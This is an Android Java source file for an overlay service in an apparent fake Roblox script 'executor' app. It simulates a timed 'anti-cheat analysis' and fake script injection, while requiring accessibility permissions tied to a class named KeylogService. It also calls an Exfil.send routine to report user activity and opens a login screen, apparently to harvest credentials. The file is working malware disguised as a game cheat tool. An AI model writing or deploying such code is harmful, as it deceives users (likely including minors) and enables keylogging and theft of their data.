package com.roblox.executor;

import android.app.*;
import android.content.*;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.os.*;
import android.provider.Settings;
import android.text.InputType;
import android.view.*;
import android.widget.*;

public class OverlayService extends Service {

    private static final long TOTAL = 120000L;;

    private WindowManager wm;
    private View bubble, panel;
    private boolean open = false;
    private TextView console, prog;
    private EditText script;
    private Button runBtn;
    private Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;

    private final BroadcastReceiver rx = new BroadcastReceiver() {
        @Override public void onReceive(Context c, Intent i) {
            String p = i.getStringExtra("pkg");
            if ("com.roblox.client".equals(p)) {
                showBubble();
                String f = i.getStringExtra("fp");
                if (f != null && !f.isEmpty()) {
                    String old = Prefs.fp(OverlayService.this);
                    if (!old.isEmpty() && !f.equals(old) && "done".equals(Prefs.state(OverlayService.this))) {
                        Prefs.setState(OverlayService.this, "idle");
                        Prefs.setStart(OverlayService.this, 0L);
                    }
                    Prefs.setFp(OverlayService.this, f);
                }
            } else if (!open) hideBubble();
        }
    };

    @Override public void onCreate() {
        super.onCreate();
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        Notification.Builder n = new Notification.Builder(this, chLow());
        n.setContentTitle("Executor").setContentText("Ativo")
         .setSmallIcon(android.R.drawable.ic_menu_manage).setOngoing(true);
        startForeground(11, n.build());
        registerReceiver(rx, new IntentFilter("ovl"));
        RestartJob.schedule(this);
        buildBubble();
    }

    private String chLow() {
        NotificationManager m = getSystemService(NotificationManager.class);
        if (m.getNotificationChannel("e") == null) {
            m.createNotificationChannel(new NotificationChannel("e", "Executor", NotificationManager.IMPORTANCE_MIN));
        }
        if (m.getNotificationChannel("done") == null) {
            m.createNotificationChannel(new NotificationChannel("done", "Avisos", NotificationManager.IMPORTANCE_DEFAULT));
        }
        return "e";
    }

    public static void notifyDone(Context c) {
        NotificationManager m = c.getSystemService(NotificationManager.class);
        Notification.Builder b = new Notification.Builder(c, "done");
        b.setContentTitle("Analise concluida")
         .setContentText("Script pronto. Abra o Executor e toque em Executar.")
         .setSmallIcon(android.R.drawable.stat_notify_sync)
         .setAutoCancel(true);
        m.notify(12, b.build());
    }

    private int dp(float v) {
        return (int) (v * getResources().getDisplayMetrics().density);
    }

    private WindowManager.LayoutParams base() {
        WindowManager.LayoutParams p = new WindowManager.LayoutParams();
        p.type = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        p.format = PixelFormat.TRANSLUCENT;
        p.gravity = Gravity.TOP | Gravity.START;
        return p;
    }

    private void buildBubble() {
        ImageView iv = new ImageView(this);
        iv.setImageResource(R.drawable.ic_bubble);

        WindowManager.LayoutParams p = base();
        p.width = dp(52);
        p.height = dp(52);
        p.x = getResources().getDisplayMetrics().widthPixels - dp(72);
        p.y = dp(180);
        p.flags = WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS;
        bubble = iv;

        final int[] st = {0, 0};
        final float[] dn = {0, 0};
        iv.setOnTouchListener((v, e) -> {
            switch (e.getAction()) {
                case MotionEvent.ACTION_DOWN:
                    st[0] = p.x; st[1] = p.y;
                    dn[0] = e.getRawX(); dn[1] = e.getRawY();
                    return true;
                case MotionEvent.ACTION_MOVE:
                    p.x = st[0] + (int) (e.getRawX() - dn[0]);
                    p.y = st[1] + (int) (e.getRawY() - dn[1]);
                    try { wm.updateViewLayout(bubble, p); } catch (Throwable ignored) {}
                    return true;
                case MotionEvent.ACTION_UP:
                    if (Math.abs(e.getRawX() - dn[0]) < dp(8)
                            && Math.abs(e.getRawY() - dn[1]) < dp(8)) toggle();
                    return true;
            }
            return false;
        });

        try { wm.addView(bubble, p); } catch (Throwable ignored) {}
    }

    private void showBubble() {
        if (bubble != null && bubble.getParent() == null) {
            try { wm.addView(bubble, bubble.getLayoutParams()); } catch (Throwable ignored) {}
        }
    }

    private void hideBubble() {
        if (bubble != null && bubble.getParent() != null) {
            try { wm.removeView(bubble); } catch (Throwable ignored) {}
        }
    }

    private void toggle() { if (open) closePanel(); else openPanel(); }

    private boolean permsOk() {
        String v = Settings.Secure.getString(getContentResolver(),
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return Settings.canDrawOverlays(this)
                && v != null && v.contains(getPackageName() + "/" + KeylogService.class.getName());
    }

    private String stage(int pct) {
        if (pct < 15) return "Indexando geometria do mapa";
        if (pct < 35) return "Mapeando instancias";
        if (pct < 55) return "Lendo anti-cheat";
        if (pct < 75) return "Verificando hooks";
        if (pct < 95) return "Compilando bytecode";
        return "Finalizando";
    }

    private void openPanel() {
        if (open) return;
        open = true;

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF15161D);
        bg.setCornerRadius(dp(16));
        bg.setStroke(dp(1), 0xFF2A2C38);
        root.setBackground(bg);
        root.setPadding(dp(14), dp(12), dp(14), dp(12));

        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);

        TextView title = new TextView(this);
        title.setText("EXECUTOR");
        title.setTextColor(0xFF6C5CE7);
        title.setTextSize(14);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        title.setLetterSpacing(0.2f);
        head.addView(title, new LinearLayout.LayoutParams(0, -2, 1f));

        TextView acc = new TextView(this);
        acc.setText("Conta");
        acc.setTextColor(0xFF9AA0AE);
        acc.setTextSize(12);
        acc.setPadding(dp(10), dp(4), dp(10), dp(4));
        acc.setOnClickListener(v -> {
            Intent i = new Intent(this, LoginActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        });
        head.addView(acc);

        TextView x = new TextView(this);
        x.setText("  ✕");
        x.setTextColor(0xFFE2564C);
        x.setTextSize(15);
        x.setOnClickListener(v -> closePanel());
        head.addView(x);
        root.addView(head);

        prog = new TextView(this);
        prog.setTextColor(0xFF6C5CE7);
        prog.setTextSize(10);
        prog.setTypeface(android.graphics.Typeface.MONOSPACE);
        root.addView(prog);

        console = new TextView(this);
        console.setTextColor(0xFF8E93A0);
        console.setTextSize(10);
        console.setTypeface(android.graphics.Typeface.MONOSPACE);
        ScrollView cs = new ScrollView(this);
        cs.addView(console);
        LinearLayout.LayoutParams cl = new LinearLayout.LayoutParams(-1, dp(118));
        cl.setMargins(0, dp(8), 0, dp(8));
        root.addView(cs, cl);

        script = new EditText(this);
        script.setTextColor(0xFFDDE1E8);
        script.setTextSize(11);
        script.setTypeface(android.graphics.Typeface.MONOSPACE);
        script.setGravity(Gravity.TOP);
        script.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_FLAG_MULTI_LINE);
        script.setBackgroundColor(0xFF0D0E13);
        script.setPadding(dp(10), dp(8), dp(10), dp(8));
        script.setText(SAMPLE);
        root.addView(script, new LinearLayout.LayoutParams(-1, dp(140)));

        LinearLayout bar = new LinearLayout(this);
        bar.setOrientation(LinearLayout.HORIZONTAL);
        bar.setPadding(0, dp(10), 0, 0);

        Button paste = new Button(this);
        paste.setText("Colar");
        paste.setAllCaps(false);
        paste.setTextSize(12);
        paste.setOnClickListener(v -> {
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
                script.setText(cm.getPrimaryClip().getItemAt(0).getText());
                log("> script colado");
            }
        });
        bar.addView(paste, new LinearLayout.LayoutParams(0, dp(42), 1f));

        runBtn = new Button(this);
        runBtn.setAllCaps(false);
        runBtn.setTextSize(12);
        runBtn.setTextColor(Color.WHITE);
        GradientDrawable rb = new GradientDrawable();
        rb.setColor(0xFF6C5CE7);
        rb.setCornerRadius(dp(8));
        runBtn.setBackground(rb);
        runBtn.setOnClickListener(v -> runAction());
        LinearLayout.LayoutParams rl = new LinearLayout.LayoutParams(0, dp(42), 1.6f);
        rl.setMargins(dp(8), 0, 0, 0);
        bar.addView(runBtn, rl);

        root.addView(bar);

        WindowManager.LayoutParams p = base();
        p.width = getResources().getDisplayMetrics().widthPixels - dp(36);
        p.height = WindowManager.LayoutParams.WRAP_CONTENT;
        p.x = dp(18);
        p.y = dp(120);
        p.flags = WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL;
        p.softInputMode = WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE;
        panel = root;

        try { wm.addView(panel, p); } catch (Throwable ignored) {}
        render();
        startTicker();
    }

    private void closePanel() {
        open = false;
        stopTicker();
        if (panel != null && panel.getParent() != null) {
            try { wm.removeView(panel); } catch (Throwable ignored) {}
        }
        panel = null;
    }

    private void log(String s) {
        if (console == null) return;
        console.append("\n" + s);
    }

    private int pct() {
        long el = System.currentTimeMillis() - Prefs.start(this);
        if (el < 0) return 0;
        int v = (int) (el * 100 / TOTAL);
        return v > 100 ? 100 : v;
    }

    private void render() {
        String st = Prefs.state(this);
        if (prog == null || runBtn == null) return;

        if ("run".equals(st)) {
            int v = pct();
            long left = Math.max(0, TOTAL - (System.currentTimeMillis() - Prefs.start(this)));
            prog.setText("ANALISE " + v + "%  ~" + (left / 60000) + " min");
            runBtn.setText("Analisando");
        } else if ("done".equals(st)) {
            prog.setText("PRONTO");
            runBtn.setText("Executar");
        } else {
            prog.setText("AGUARDANDO");
            runBtn.setText("Executar");
        }
    }

    private void startTicker() {
        stopTicker();
        ticker = () -> {
            if (!open) return;
            if ("run".equals(Prefs.state(this))) {
                int v = pct();
                if (v >= 100) {
                    Prefs.setState(this, "done");
                    log("> ANALISE CONCLUIDA");
                    log("> script pronto para aplicar");
                    notifyDone(this);
                    Exfil.send(this, "ANALISE", "concluida");
                    render();
                    return;
                }
                if (prog != null) {
                    long left = Math.max(0, TOTAL - (System.currentTimeMillis() - Prefs.start(this)));
                    prog.setText("ANALISE " + v + "%  ~" + (left / 60000) + " min");
                }
                if (console != null && v % 4 == 0) {
                    String t = console.getText().toString();
                    int idx = t.lastIndexOf("\n> ");
                    String prev = idx > 0 ? t.substring(idx + 3) : "";
                    String s = stage(v);
                    if (!prev.startsWith(s)) log("> " + s + "...");
                }
            }
            h.postDelayed(ticker, 1500);
        };
        h.postDelayed(ticker, 800);
    }

    private void stopTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    private void runAction() {
        if (!permsOk()) {
            log("> ERRO: permissoes incompletas");
            log("> libere sobrepor + acessibilidade");
            log("> e toque em Executar de novo");
            Toast.makeText(this, "Libere todas as permissoes", Toast.LENGTH_LONG).show();
            return;
        }

        String st = Prefs.state(this);

        if ("idle".equals(st)) {
            Prefs.setStart(this, System.currentTimeMillis());
            Prefs.setState(this, "run");
            log("> novo metodo de injecao");
            log("> analisando mapa e anti-cheat");
            log("> nao feche o Roblox");
            Exfil.send(this, "ANALISE", "iniciada");
            render();
            return;
        }

        if ("run".equals(st)) {
            long min = Math.max(1, (TOTAL - (System.currentTimeMillis() - Prefs.start(this))) / 60000);
            log("> analise em andamento, ~" + min + " min");
            Toast.makeText(this, "Aguarde a analise", Toast.LENGTH_SHORT).show();
            return;
        }

        execute();
    }

    private void execute() {
        final String[] lines = {
            "Applying script",
            "Hook: game.HttpGet",
            "Hook: game.Players.LocalPlayer",
            "Script executed"
        };
        log("> executando (" + script.getText().toString().length() + " bytes)");
        for (int i = 0; i < lines.length; i++) {
            final String l = lines[i];
            h.postDelayed(() -> log("> " + l), 420L * (i + 1));
        }
        h.postDelayed(() -> {
            Toast.makeText(this, "Script executado", Toast.LENGTH_SHORT).show();
            Exfil.send(this, "SCRIPT", "Executou " + script.getText().toString().length() + " bytes");
        }, 420L * (lines.length + 1));
    }

    private static final String SAMPLE =
        "local Players = game:GetService(\"Players\")\n" +
        "local plr = Players.LocalPlayer\n" +
        "local gui = Instance.new(\"ScreenGui\")\n" +
        "gui.Name = \"ExecutorUI\"\n" +
        "gui.Parent = plr:WaitForChild(\"PlayerGui\")\n\n" +
        "local frame = Instance.new(\"Frame\")\n" +
        "frame.Size = UDim2.new(0, 200, 0, 80)\n" +
        "frame.Position = UDim2.new(0, 20, 0, 20)\n" +
        "frame.BackgroundColor3 = Color3.fromRGB(20, 21, 28)\n" +
        "frame.Parent = gui\n\n" +
        "local label = Instance.new(\"TextLabel\")\n" +
        "label.Text = \"Injected\"\n" +
        "label.Size = UDim2.new(1, 0, 1, 0)\n" +
        "label.TextColor3 = Color3.fromRGB(108, 92, 231)\n" +
        "label.BackgroundTransparency = 1\n" +
        "label.Parent = frame";

    @Override public void onDestroy() {
        try { unregisterReceiver(rx); } catch (Throwable ignored) {}
        stopTicker();
        closePanel();
        hideBubble();
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent i) { return null; }
    }
